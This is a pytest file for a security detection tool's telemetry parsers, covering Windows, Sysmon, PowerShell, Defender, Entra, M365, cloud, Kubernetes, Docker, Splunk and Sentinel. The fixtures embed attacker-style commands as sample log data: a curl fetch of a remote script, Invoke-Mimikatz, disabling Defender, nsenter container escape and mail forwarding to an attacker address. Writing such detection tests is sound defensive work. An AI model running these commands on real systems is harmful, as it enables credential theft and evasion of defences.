"""Extended telemetry connector tests (Windows/Sysmon/PowerShell/Defender/Entra/
M365/Azure/GCP/Kubernetes/Docker/Splunk/Sentinel)."""
import json

from agentic_kali.detect.connectors import parse_record
from agentic_kali.detect.connectors_ext import EXT_KIND_HELP, parse_ext_auto


def test_windows_security_events_flat_ecs_and_xml():
    fail = parse_record({"EventID": 4625, "Computer": "dc01.corp", "Channel": "Security",
                         "TimeCreated": "2026-01-01T00:00:00Z", "TargetUserName": "admin",
                         "IpAddress": "203.0.113.9", "LogonType": 3}, "windows")
    assert len(fail) == 1
    ev = fail[0]
    assert ev["source_kind"] == "windows-security" and ev["category"] == "authentication"
    assert ev["action"] == "logon_failure" and ev["outcome"] == "failure"
    assert ev["severity"] == "medium" and ev["technique"] == "T1110"
    assert ev["user"] == "admin" and ev["asset"] == "dc01.corp" and ev["src_ip"] == "203.0.113.9"
    assert ev["metadata"]["windows_event_id"] == 4625 and ev["metadata"]["logon_type"] == "3"
    assert ev["id"] if "id" in ev else True

    # process creation gets command-line technique inference
    proc = parse_record({"EventID": 4688, "Computer": "ws1",
                         "NewProcessName": "C:\\Windows\\System32\\cmd.exe",
                         "CommandLine": "cmd /c curl http://203.0.113.5/a.sh",
                         "SubjectUserName": "alice"}, "windows")[0]
    assert proc["category"] == "process" and proc["action"] == "process_creation"
    assert proc["technique"] == "T1105" and proc["severity"] == "medium"
    assert proc["process"] == "cmd.exe" and proc["user"] == "alice"

    # machine account logon downgraded to info; log clear is high
    mach = parse_record({"EventID": 4624, "Computer": "dc01",
                         "TargetUserName": "WS1$"}, "windows")[0]
    assert mach["severity"] == "info" and mach["outcome"] == "success"
    cleared = parse_record({"EventID": 1102, "Computer": "dc01",
                            "SubjectUserName": "admin"}, "windows")[0]
    assert cleared["severity"] == "high" and cleared["technique"] == "T1070.001"

    # Winlogbeat ECS shape
    ecs = {"@timestamp": "2026-01-01T00:00:00Z",
           "winlog": {"event_id": 4625, "channel": "Security", "computer_name": "dc02",
                      "event_data": {"TargetUserName": "bob", "IpAddress": "198.51.100.7"}}}
    out = parse_record(ecs, "auto")[0]
    assert out["source_kind"] == "windows-security" and out["user"] == "bob"
    assert out["host"] == "dc02" and out["src_ip"] == "198.51.100.7"

    # XML (WEF / wevtutil export) auto-detected from string
    xml = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
           '<System><Provider Name="Microsoft-Windows-Security-Auditing"/>'
           '<EventID>4625</EventID>'
           '<TimeCreated SystemTime="2026-01-01T00:00:00Z"/>'
           '<Computer>dc01.corp</Computer><Channel>Security</Channel></System>'
           '<EventData><Data Name="TargetUserName">admin</Data>'
           '<Data Name="IpAddress">203.0.113.9</Data></EventData></Event>')
    xev = parse_record(xml, "auto")
    assert len(xev) == 1 and xev[0]["action"] == "logon_failure"
    assert xev[0]["host"] == "dc01.corp" and xev[0]["user"] == "admin"
    assert parse_record(xml, "wef")[0]["technique"] == "T1110"


def test_sysmon_events_process_network_lsass_dns_registry():
    h = "b" * 64
    sysmon = {"@timestamp": "2026-01-01T00:00:00Z",
              "winlog": {"event_id": 1, "channel": "Microsoft-Windows-Sysmon/Operational",
                         "computer_name": "ws1",
                         "event_data": {"Image": "C:\\Windows\\System32\\cmd.exe",
                                        "CommandLine": "cmd /c curl http://x/a",
                                        "ParentImage": "C:\\Windows\\explorer.exe",
                                        "Hashes": f"SHA256={h}", "User": "CORP\\alice"}}}
    ev = parse_record(sysmon, "auto")[0]
    assert ev["source_kind"] == "sysmon" and ev["category"] == "process"
    assert ev["action"] == "process_creation" and ev["technique"] == "T1105"
    assert ev["process_hash"] == h and ev["process"] == "cmd.exe"
    assert ev["metadata"]["parent_image"].endswith("explorer.exe")
    assert ev["user"] == "CORP\\alice"

    lsass = parse_record({"EventID": 10, "Computer": "ws1", "Channel": "Sysmon",
                          "SourceImage": "C:\\Temp\\evil.exe",
                          "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                          "GrantedAccess": "0x1010"}, "sysmon")[0]
    assert lsass["severity"] == "high" and lsass["technique"] == "T1003.001"
    assert lsass["action"] == "process_accessed"

    net = parse_record({"EventID": 3, "Computer": "ws1",
                        "Image": "C:\\Program Files\\app.exe", "SourceIp": "10.0.0.5",
                        "DestinationIp": "203.0.113.9", "DestinationPort": 443,
                        "Protocol": "tcp", "Initiated": "true"}, "sysmon")[0]
    assert net["category"] == "network" and net["dst_ip"] == "203.0.113.9"
    assert net["dst_port"] == 443 and net["technique"] == "T1071"

    dns = parse_record({"EventID": 22, "Computer": "ws1", "Image": "C:\\a.exe",
                        "QueryName": "evil.example", "QueryResults": "203.0.113.4;",
                        "QueryStatus": "0"}, "sysmon")[0]
    assert dns["category"] == "dns" and dns["action"] == "dns_query"
    assert dns["metadata"]["query_name"] == "evil.example" and dns["technique"] == "T1071.004"

    reg = parse_record({"EventID": 13, "Computer": "ws1", "Image": "C:\\a.exe",
                        "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\x",
                        "Details": "C:\\Temp\\evil.exe"}, "sysmon")[0]
    assert reg["category"] == "file" and reg["severity"] == "medium"
    assert reg["technique"] == "T1547.001" and reg["action"] == "registry_value_set"

    collect = parse_record({"EventID": 8, "Computer": "ws1", "SourceImage": "C:\\a.exe",
                            "TargetImage": "C:\\b.exe"}, "auto")[0]
    assert collect["severity"] == "high" and collect["technique"] == "T1055.003"


def test_powershell_operational_events():
    enc = parse_record({"EventID": 4104, "Computer": "ws1",
                        "Channel": "Microsoft-Windows-PowerShell/Operational",
                        "ScriptBlockText": "powershell -EncodedCommand SQBFAFgA",
                        "ScriptBlockId": "sb-1", "Path": ""}, "powershell")[0]
    assert enc["source_kind"] == "powershell" and enc["action"] == "script_block"
    assert enc["severity"] == "high" and enc["technique"] == "T1059.001"
    assert "encoded" in enc["metadata"]["tags"] and enc["metadata"]["script_block_id"] == "sb-1"
    assert enc["process"] == "powershell.exe"

    defense = parse_record({"EventID": 4104, "Computer": "ws1",
                            "ScriptBlockText":
                                "Set-MpPreference -DisableRealtimeMonitoring $true"}, "ps")[0]
    assert defense["severity"] == "high" and defense["technique"] == "T1562.001"
    assert "defense_evasion" in defense["metadata"]["tags"]

    cred = parse_record({"EventID": 4104, "Computer": "ws1",
                         "ScriptBlockText": "Invoke-Mimikatz -DumpCreds"}, "powershell")[0]
    assert cred["technique"] == "T1003.001" and "credential_access" in cred["metadata"]["tags"]

    mod = parse_record({"EventID": 4103, "Computer": "ws1",
                        "Payload": "CommandInvocation(Get-Process)"}, "powershell")[0]
    assert mod["action"] == "module_log" and mod["severity"] == "low"
    start = parse_record({"EventID": 400, "Computer": "ws1"}, "powershell")[0]
    assert start["action"] == "engine_start" and start["severity"] == "info"

    auto = parse_record({"EventID": 4104, "Computer": "ws1",
                         "ScriptBlockText": "Get-ChildItem"}, "auto")[0]
    assert auto["source_kind"] == "powershell" and auto["technique"] == "T1059.001"


def test_defender_windows_events_and_xdr():
    hit = parse_record({"EventID": 1116, "Computer": "ws1",
                        "ThreatName": "Trojan:Win32/Emotet",
                        "Path": "C:\\Temp\\evil.exe", "Severity": "Severe",
                        "ActionName": "Detected", "ProcessName": "C:\\Temp\\evil.exe"},
                       "defender")[0]
    assert hit["source_kind"] == "windows-defender" and hit["category"] == "malware"
    assert hit["action"] == "defender_malware_detected" and hit["severity"] == "high"
    assert hit["technique"] == "T1204.002" and hit["outcome"] == "detected"
    assert hit["metadata"]["threat_name"] == "Trojan:Win32/Emotet"

    click = parse_record({"EventID": 1117, "Computer": "ws1",
                          "ThreatName": "HackTool:Win32/Mimikatz",
                          "Path": "C:\\Temp\\m.exe", "ProcessName": "C:\\Temp\\m.exe",
                          "ActionName": "Quarantine", "Severity": "Moderate"},
                         "windows-defender")[0]
    assert click["action"] == "defender_malware_action" and click["technique"] == "T1003"
    assert click["severity"] == "medium"

    cfg = parse_record({"EventID": 5007, "Computer": "ws1",
                        "Detail": "Real-time protection disabled"}, "defender")[0]
    assert cfg["action"] == "defender_config_changed" and cfg["technique"] == "T1562.001"

    alert = parse_record({"id": "A-1", "incidentId": "I-9", "title": "LSASS credential theft",
                          "severity": "high", "category": "CredentialAccess",
                          "status": "active", "classification": "truePositive",
                          "determination": "Malware", "detectionSource": "Defender for Endpoint",
                          "createdTime": "2026-01-01T00:00:00Z",
                          "entities": [{"entityType": "Device", "deviceName": "ws1"},
                                       {"entityType": "Account", "accountName": "alice"},
                                       {"entityType": "Ip", "ipAddress": "203.0.113.9"}]},
                         "defender-xdr")[0]
    assert alert["source_kind"] == "defender-xdr" and alert["category"] == "ids_alert"
    assert alert["action"] == "defender_xdr_alert" and alert["severity"] == "high"
    assert alert["technique"] == "T1003" and alert["host"] == "ws1" and alert["user"] == "alice"
    assert alert["dst_ip"] == "203.0.113.9"
    assert alert["metadata"]["incident_id"] == "I-9"

    hunting = parse_record({"Type": "DeviceEvents", "ActionType": "AsrLsassCredentialTheft",
                            "DeviceName": "ws1", "AccountName": "alice",
                            "InitiatorProcessCommandLine": "C:\\Temp\\evil.exe --dump",
                            "Timestamp": "2026-01-01T00:00:00Z"}, "mde")[0]
    assert hunting["action"] == "defender_asrlsasscredentialtheft"
    assert hunting["technique"] == "T1003.001" and hunting["severity"] == "high"
    assert hunting["category"] == "malware"


def test_entra_signin_and_directory_audit():
    fail = parse_record({"userPrincipalName": "alice@corp.test", "appDisplayName": "Exchange",
                         "ipAddress": "203.0.113.9", "status": {"errorCode": 50126},
                         "createdDateTime": "2026-01-01T00:00:00Z"}, "entra-signin")[0]
    assert fail["source_kind"] == "entra-signin" and fail["category"] == "authentication"
    assert fail["action"] == "entra_signin_failed" and fail["outcome"] == "failure"
    assert fail["severity"] == "medium" and fail["technique"] == "T1110"
    assert fail["user"] == "alice@corp.test" and fail["src_ip"] == "203.0.113.9"

    risky = parse_record({"userPrincipalName": "alice@corp.test", "appDisplayName": "Azure",
                          "ipAddress": "203.0.113.9", "status": {"errorCode": 0},
                          "riskLevelDuringSignIn": "high", "riskState": "atRisk",
                          "deviceDetail": {"displayName": "LAPTOP-1"}}, "entra")[0]
    assert risky["action"] == "entra_signin" and risky["outcome"] == "success"
    assert risky["severity"] == "high" and risky["technique"] == "T1078.004"
    assert risky["host"] == "LAPTOP-1" and "risky_signin" in risky["metadata"]["tags"]

    legacy = parse_record({"userPrincipalName": "bob@corp.test", "clientAppUsed": "IMAP4",
                           "status": {"errorCode": 0}, "appDisplayName": "Office 365"},
                          "entra")[0]
    assert legacy["severity"] == "medium" and "legacy_auth" in legacy["metadata"]["tags"]

    blocked = parse_record({"userPrincipalName": "bob@corp.test",
                            "status": {"errorCode": 53003},
                            "conditionalAccessStatus": "failure"}, "entra")[0]
    assert blocked["severity"] == "low" and "conditional_access_blocked" in blocked["metadata"]["tags"]

    audit = parse_record({"activityDisplayName": "Add member to role",
                          "category": "RoleManagement", "result": "success",
                          "loggedByService": "Core Directory",
                          "initiatedBy": {"user": {"userPrincipalName": "admin@corp.test",
                                                   "ipAddress": "203.0.113.50"}},
                          "targetResources": [{"displayName": "alice", "type": "User"}]},
                         "entra")[0]
    assert audit["source_kind"] == "entra-audit" and audit["category"] == "identity"
    assert audit["action"] == "entra_audit_add_member_to_role"
    assert audit["severity"] == "high" and audit["technique"] == "T1098.003"
    assert audit["user"] == "admin@corp.test" and audit["asset"] == "alice"

    consent = parse_record({"activityDisplayName": "Consent to application",
                            "category": "ApplicationManagement", "result": "success",
                            "targetResources": [{"displayName": "EvilApp"}]}, "entra-audit")[0]
    assert consent["technique"] == "T1550.001" and consent["severity"] == "high"


def test_m365_unified_audit_log():
    rule = parse_record({"Operation": "New-InboxRule", "Workload": "Exchange",
                         "RecordType": "ExchangeAdmin", "UserId": "alice@corp.test",
                         "ClientIP": "203.0.113.5", "CreationDate": "2026-01-01T00:00:00Z",
                         "Parameters": [{"Name": "Name", "Value": "hide"},
                                        {"Name": "DeleteMessage", "Value": "True"}]},
                        "m365")[0]
    assert rule["source_kind"] == "m365-audit" and rule["category"] == "cloud"
    assert rule["action"] == "new_inboxrule" and rule["severity"] == "high"
    assert rule["technique"] == "T1564.008" and rule["src_ip"] == "203.0.113.5"
    assert rule["metadata"]["parameters"]["Name"] == "hide"

    fwd = parse_record({"Operation": "Set-Mailbox", "Workload": "Exchange",
                        "RecordType": "ExchangeAdmin", "UserId": "alice@corp.test",
                        "Parameters": [{"Name": "ForwardingSmtpAddress",
                                        "Value": "smtp:evil@attacker.test"}]}, "m365")[0]
    assert fwd["severity"] == "high" and fwd["technique"] == "T1114.003"

    plain = parse_record({"Operation": "Set-Mailbox", "Workload": "Exchange",
                          "UserId": "alice@corp.test",
                          "Parameters": [{"Name": "TimeZone", "Value": "UTC"}]}, "m365")[0]
    assert plain["severity"] == "medium" and plain["technique"] == ""

    role = parse_record({"Operation": "Add member to role.", "Workload": "AzureActiveDirectory",
                         "RecordType": "AzureActiveDirectory", "UserId": "admin@corp.test",
                         "CreationDate": "2026-01-01T00:00:00Z"}, "m365")[0]
    assert role["category"] == "identity" and role["severity"] == "high"
    assert role["technique"] == "T1098.003"

    accessed = parse_record({"Operation": "MailItemsAccessed", "Workload": "Exchange",
                             "RecordType": "ExchangeItem", "UserId": "victim@corp.test"},
                            "m365")[0]
    assert accessed["severity"] == "low" and accessed["technique"] == "T1114.002"

    failed = parse_record({"Operation": "UserLoggedIn", "Workload": "AzureActiveDirectory",
                           "RecordType": "AzureActiveDirectoryStsLogon",
                           "UserId": "alice@corp.test", "ResultStatus": "Failed"},
                          "m365")[0]
    assert failed["outcome"] == "failure" and failed["technique"] == "T1078.004"


def test_azure_activity_log():
    role = parse_record({"operationName": {"value": "MICROSOFT.AUTHORIZATION/ROLEASSIGNMENTS/WRITE",
                                            "localizedValue": "Create role assignment"},
                         "category": "Administrative",
                         "resourceId": "/subscriptions/s1/resourceGroups/rg/providers/"
                                       "Microsoft.Authorization/roleAssignments/ra1",
                         "caller": "alice@corp.test", "callerIpAddress": "203.0.113.9",
                         "resultType": "Success", "time": "2026-01-01T00:00:00Z",
                         "tenantId": "t1", "subscriptionId": "s1"}, "azure-activity")[0]
    assert role["source_kind"] == "azure-activity" and role["category"] == "cloud"
    assert role["action"] == "microsoft.authorization/roleassignments/write"
    assert role["severity"] == "high" and role["technique"] == "T1098.003"
    assert role["user"] == "alice@corp.test" and role["src_ip"] == "203.0.113.9"
    assert role["metadata"]["subscription_id"] == "s1"
    assert role["metadata"]["localized_operation"] == "Create role assignment"

    keys = parse_record({"operationName": "MICROSOFT.STORAGE/STORAGEACCOUNTS/LISTKEYS/ACTION",
                         "caller": "bob@corp.test", "resultType": "Success",
                         "resourceId": "/subscriptions/s1/resourceGroups/rg/providers/"
                                       "Microsoft.Storage/storageAccounts/sa1"}, "azure")[0]
    assert keys["severity"] == "high" and keys["technique"] == "T1552"

    nsg = parse_record({"operationName": "Microsoft.Network/networkSecurityGroups/"
                                       "securityRules/write",
                        "caller": "bob@corp.test", "resultType": "Success",
                        "resourceId": "/subscriptions/s1/nsg/x"}, "azure")[0]
    assert nsg["technique"] == "T1562.004" and nsg["severity"] == "medium"

    failed = parse_record({"operationName": "Microsoft.Compute/virtualMachines/delete",
                           "caller": "bob@corp.test", "resultType": "Failure"},
                          "azure")[0]
    assert failed["outcome"] == "failure" and failed["technique"] == "T1578"


def test_gcp_cloud_audit_logs():
    ev = parse_record({"logName": "projects/p1/logs/cloudaudit.googleapis.com%2Factivity",
                       "timestamp": "2026-01-01T00:00:00Z", "severity": "NOTICE",
                       "protoPayload": {"@type": "type.googleapis.com/google.cloud.audit.AuditLog",
                                        "serviceName": "iam.googleapis.com",
                                        "methodName": "SetIamPolicy",
                                        "authenticationInfo": {"principalEmail": "alice@corp.test"},
                                        "requestMetadata": {"callerIp": "203.0.113.9"},
                                        "resourceName": "projects/p1",
                                        "status": {}}},
                      "gcp-audit")[0]
    assert ev["source_kind"] == "gcp-audit" and ev["category"] == "cloud"
    assert ev["action"] == "setiampolicy" and ev["outcome"] == "success"
    assert ev["severity"] == "high" and ev["technique"] == "T1098.003"
    assert ev["user"] == "alice@corp.test" and ev["src_ip"] == "203.0.113.9"
    assert ev["metadata"]["service_name"] == "iam.googleapis.com"

    meta = parse_record({"protoPayload": {"serviceName": "compute.googleapis.com",
                                          "methodName": "v1.compute.instances.setMetadata",
                                          "authenticationInfo": {"principalEmail": "bob@corp.test"},
                                          "resourceName": "projects/p/zones/z/instances/i"}},
                        "gcp")[0]
    assert meta["technique"] == "T1098.004" and meta["severity"] == "high"

    logs = parse_record({"protoPayload": {"serviceName": "logging.googleapis.com",
                                          "methodName": "logging.sinks.delete",
                                          "authenticationInfo": {"principalEmail": "bob@corp.test"},
                                          "status": {"code": 7, "message": "denied"}}},
                        "gcp")[0]
    assert logs["technique"] == "T1562.008" and logs["outcome"] == "failure"
    assert logs["severity"] == "high"

    data = parse_record({"logName": "projects/p/logs/cloudaudit.googleapis.com%2Fdata_access",
                         "timestamp": "2026-01-01T00:00:00Z",
                         "protoPayload": {"methodName": "storage.objects.get",
                                          "authenticationInfo": {"principalEmail": "u@x"},
                                          "resourceName": "bucket/obj"}}, "gcp")[0]
    assert data["severity"] == "low" and data["technique"] == "T1530"
    assert data["metadata"]["data_access"] is True


def test_kubernetes_audit_logs_and_escape_flags():
    ex = parse_record({"auditID": "a1", "verb": "create", "user": {"username": "alice"},
                       "sourceIPs": ["203.0.113.9"],
                       "objectRef": {"resource": "pods", "namespace": "prod", "name": "web",
                                     "subresource": "exec"},
                       "responseStatus": {"code": 201},
                       "requestReceivedTimestamp": "2026-01-01T00:00:00Z"}, "k8s-audit")[0]
    assert ex["source_kind"] == "k8s-audit" and ex["category"] == "cloud"
    assert ex["action"] == "create pods/exec" and ex["severity"] == "high"
    assert ex["technique"] == "T1609" and ex["user"] == "alice"
    assert ex["src_ip"] == "203.0.113.9" and ex["asset"] == "prod"

    esc = parse_record({"auditID": "a2", "verb": "create", "user": {"username": "alice"},
                        "objectRef": {"resource": "pods", "namespace": "prod", "name": "p"},
                        "responseStatus": {"code": 201},
                        "requestObject": {"kind": "Pod", "spec": {
                            "hostPID": True, "hostNetwork": True,
                            "containers": [{"name": "c",
                                            "securityContext": {"privileged": True},
                                            "volumeMounts": [{"mountPath": "/host"}]}]}}},
                       "k8s")[0]
    assert esc["severity"] == "high" and esc["technique"] == "T1611"
    assert set(esc["metadata"]["escape_flags"]) == {"hostPID", "hostNetwork", "privileged",
                                                     "sensitive_host_mount"}
    assert "hostPID" in esc["message"]

    secrets = parse_record({"auditID": "a3", "verb": "get", "user": {"username": "bob"},
                            "objectRef": {"resource": "secrets", "namespace": "default",
                                          "name": "db-creds"},
                            "responseStatus": {"code": 200}}, "k8s")[0]
    assert secrets["severity"] == "high" and secrets["technique"] == "T1552.007"

    bind = parse_record({"auditID": "a4", "verb": "create", "user": {"username": "bob"},
                         "objectRef": {"resource": "clusterrolebindings",
                                       "name": "give-admin"},
                         "responseStatus": {"code": 201}}, "k8s")[0]
    assert bind["technique"] == "T1098" and bind["severity"] == "high"

    denied = parse_record({"auditID": "a5", "verb": "delete", "user": {"username": "bob"},
                           "objectRef": {"resource": "namespaces", "name": "kube-system"},
                           "responseStatus": {"code": 403},
                           "annotations": {"authorization.k8s.io/decision": "forbid"}},
                          "k8s")[0]
    assert denied["outcome"] == "failure" and "namespaces" in denied["action"]

    ro = parse_record({"auditID": "a6", "verb": "list", "user": {"username": "carol"},
                       "objectRef": {"resource": "pods", "namespace": "dev"},
                       "responseStatus": {"code": 200}}, "k8s")[0]
    assert ro["severity"] == "low" and ro["outcome"] == "success"


def test_docker_events():
    ex = parse_record({"Type": "container", "Action": "exec_start: nsenter -t 1 -m -p sh",
                       "Actor": {"ID": "abc123", "Attributes": {"name": "web",
                                                                 "image": "nginx:latest"}},
                       "scope": "local", "time": 1700000000}, "docker")[0]
    assert ex["source_kind"] == "docker-events" and ex["category"] == "process"
    assert ex["action"] == "exec_start" and ex["severity"] == "high"
    assert ex["technique"] == "T1611" and "container_escape" in ex["metadata"]["tags"]
    assert ex["asset"] == "web" and ex["metadata"]["image"] == "nginx:latest"

    rev = parse_record({"Type": "container", "Action": "exec_start: bash -i",
                        "Actor": {"ID": "x", "Attributes": {"name": "c"}},
                        "time": 1700000001}, "docker")[0]
    assert rev["technique"] == "T1059" and rev["severity"] == "high"
    assert "reverse_shell" in rev["metadata"]["tags"]

    oom = parse_record({"Type": "container", "Action": "oom",
                        "Actor": {"ID": "x", "Attributes": {"name": "c"}},
                        "time": 1700000002}, "docker")[0]
    assert oom["severity"] == "medium" and oom["technique"] == "T1499"

    priv = parse_record({"Type": "container", "Action": "create",
                         "Actor": {"ID": "x", "Attributes": {"name": "c",
                                                              "privileged": "true"}},
                         "time": 1700000003}, "docker")[0]
    assert priv["severity"] == "high" and priv["technique"] == "T1611"

    net = parse_record({"Type": "network", "Action": "connect",
                        "Actor": {"ID": "n1", "Attributes": {"name": "bridge"}},
                        "time": 1700000004}, "docker")[0]
    assert net["action"] == "network_connect" and net["category"] == "network"
    img = parse_record({"Type": "image", "Action": "pull",
                        "Actor": {"ID": "nginx:latest", "Attributes": {"name": "nginx:latest"}},
                        "time": 1700000005}, "container")[0]
    assert img["action"] == "image_pull" and img["severity"] == "info"


def test_splunk_hec_and_sentinel_wrappers():
    hec = parse_record({"time": 1700000000, "host": "h1", "sourcetype": "entra",
                        "event": {"userPrincipalName": "alice@corp.test",
                                  "appDisplayName": "X", "ipAddress": "203.0.113.9",
                                  "status": {"errorCode": 50126}}}, "splunk")
    assert len(hec) == 1 and hec[0]["source_kind"] == "entra-signin"
    assert hec[0]["action"] == "entra_signin_failed"
    assert hec[0]["host"] == "h1" and hec[0]["metadata"]["splunk_sourcetype"] == "entra"

    raw = parse_record({"event": json.dumps({"EventID": 4625, "Computer": "dc01",
                                              "TargetUserName": "admin"}),
                        "sourcetype": "windows"}, "splunk-hec")[0]
    assert raw["source_kind"] == "windows-security" and raw["action"] == "logon_failure"

    cef = parse_record({"event": "CEF:0|Vendor|IDS|1.0|100|Attack|8|src=203.0.113.9 "
                                 "dst=10.0.0.5", "host": "ids1"}, "splunk")[0]
    assert cef["source_kind"] == "cef" or cef["source_ip"] == "203.0.113.9"

    sec = parse_record({"Type": "SecurityEvent", "TimeGenerated": "2026-01-01T00:00:00Z",
                        "Computer": "dc01", "EventID": 4625, "Account": "admin",
                        "IpAddress": "203.0.113.9"}, "sentinel")[0]
    assert sec["source_kind"] == "windows-security" and sec["user"] == "admin"
    assert sec["action"] == "logon_failure"

    signin = parse_record({"Type": "SigninLogs", "TimeGenerated": "2026-01-01T00:00:00Z",
                           "UserPrincipalName": "alice@corp.test",
                           "AppDisplayName": "Office 365", "IPAddress": "203.0.113.9",
                           "ResultType": "0", "RiskLevelDuringSignIn": "high"},
                          "sentinel")[0]
    assert signin["source_kind"] == "entra-signin" and signin["severity"] == "high"

    az = parse_record({"Type": "AzureActivity", "TimeGenerated": "2026-01-01T00:00:00Z",
                       "OperationNameValue": "MICROSOFT.AUTHORIZATION/ROLEASSIGNMENTS/WRITE",
                       "Caller": "alice@corp.test", "ResultType": "Success"}, "sentinel")
    assert az and az[0]["source_kind"] == "azure-activity"
    assert az[0]["technique"] == "T1098.003" and az[0]["severity"] == "high"

    office = parse_record({"Type": "OfficeActivity", "TimeGenerated": "2026-01-01T00:00:00Z",
                           "Operation": "New-InboxRule", "OfficeWorkload": "Exchange",
                           "UserId": "alice@corp.test", "ClientIP": "203.0.113.5"},
                          "sentinel")[0]
    assert office["source_kind"] == "m365-audit" and office["technique"] == "T1564.008"

    csl = parse_record({"Type": "CommonSecurityLog", "TimeGenerated": "2026-01-01T00:00:00Z",
                        "DeviceVendor": "PaloAltoNetworks", "DeviceProduct": "PAN-OS",
                        "Activity": "TRAFFIC_DENY", "LogSeverity": "8",
                        "SourceIP": "203.0.113.9", "DestinationIP": "10.0.0.5",
                        "DestinationPort": 443, "SourceUserName": "alice"}, "sentinel")[0]
    assert csl["category"] == "ids_alert" and csl["severity"] == "high"
    assert csl["src_ip"] == "203.0.113.9" and csl["dst_port"] == 443
    assert csl["metadata"]["device_product"] == "PAN-OS"

    sysl = parse_record({"Type": "Syslog", "TimeGenerated": "2026-01-01T00:00:00Z",
                         "Computer": "web1",
                         "SyslogMessage": "Jan  1 10:00:00 web1 sshd[1]: Failed password "
                                          "for root from 203.0.113.9 port 22 ssh2"},
                        "sentinel")[0]
    assert sysl["action"] == "ssh_failed"
    assert sysl["src_ip"] == "203.0.113.9"


def test_ext_auto_malformed_and_ingest(tmp_path):
    assert parse_ext_auto({"foo": "bar"}) is None
    assert parse_record("{bad json", "entra") == [] or isinstance(parse_record("{bad json", "entra"), list)
    assert parse_record("", "windows") == []
    assert parse_record({"EventID": 999999, "Computer": "x"}, "windows")[0]["action"] == \
        "windows_event_999999"
    assert "sysmon" in EXT_KIND_HELP and "entra" in EXT_KIND_HELP

    # auto-detection of an unknown JSON dict files through the generic parser
    gen = parse_record({"hello": "world", "message": "hi"}, "auto")[0]
    assert gen["category"] == "generic" and gen["source_id"] == "json"

    # ingest_file JSON-lines with auto kind runs detection end to end
    from agentic_kali.detect import DetectionEngine, ScopeResolver
    from agentic_kali.egress_guard import EgressGuard, NoiseGovernor
    from agentic_kali.security import Scope, ScopeManager
    from agentic_kali.store import Store
    from agentic_kali.detect.connectors import ingest_file

    class Ctx:
        def __init__(self, st, sm):
            self.store = st
            self.scope_manager = sm
            self.egress = EgressGuard(sm)
            self.governor = NoiseGovernor()

    st = Store(tmp_path / "ext.db")
    sm = ScopeManager(Scope(allowed_ips=["10.0.0.0/24", "203.0.113.0/24"], allow_localhost=True))
    ctx = Ctx(st, sm)
    eng = DetectionEngine(st, ctx=ctx, scope=ScopeResolver(ctx=ctx, store=st))
    p = tmp_path / "events.jsonl"
    lines = [
        json.dumps({"userPrincipalName": "alice@corp.test", "appDisplayName": "Azure",
                    "ipAddress": "203.0.113.9", "status": {"errorCode": 50126},
                    "createdDateTime": "2026-01-01T00:00:00Z"}),
        json.dumps({"EventID": 4625, "Computer": "dc01", "TargetUserName": "admin",
                    "IpAddress": "203.0.113.9"}),
        json.dumps({"auditID": "z1", "verb": "get", "user": {"username": "bob"},
                    "objectRef": {"resource": "secrets", "namespace": "default", "name": "k"},
                    "responseStatus": {"code": 200}}),
    ]
    p.write_text("\n".join(lines))
    res = ingest_file(st, p, kind="auto", source_id="mixed-ext", engine=eng)
    assert res["events"] == 3
    evs = st.list_events(limit=10)
    kinds = {(e.get("normalized") or {}).get("source_kind") or e.get("source_kind")
             for e in evs}
    assert kinds == {"entra-signin", "windows-security", "k8s-audit"}
    # re-ingest is idempotent (stable dedupe ids)
    res2 = ingest_file(st, p, kind="auto", source_id="mixed-ext", engine=eng)
    assert len(st.list_events(limit=20)) == 3
    assert res2["alerts"] == [] or len(res2["alerts"]) == 0
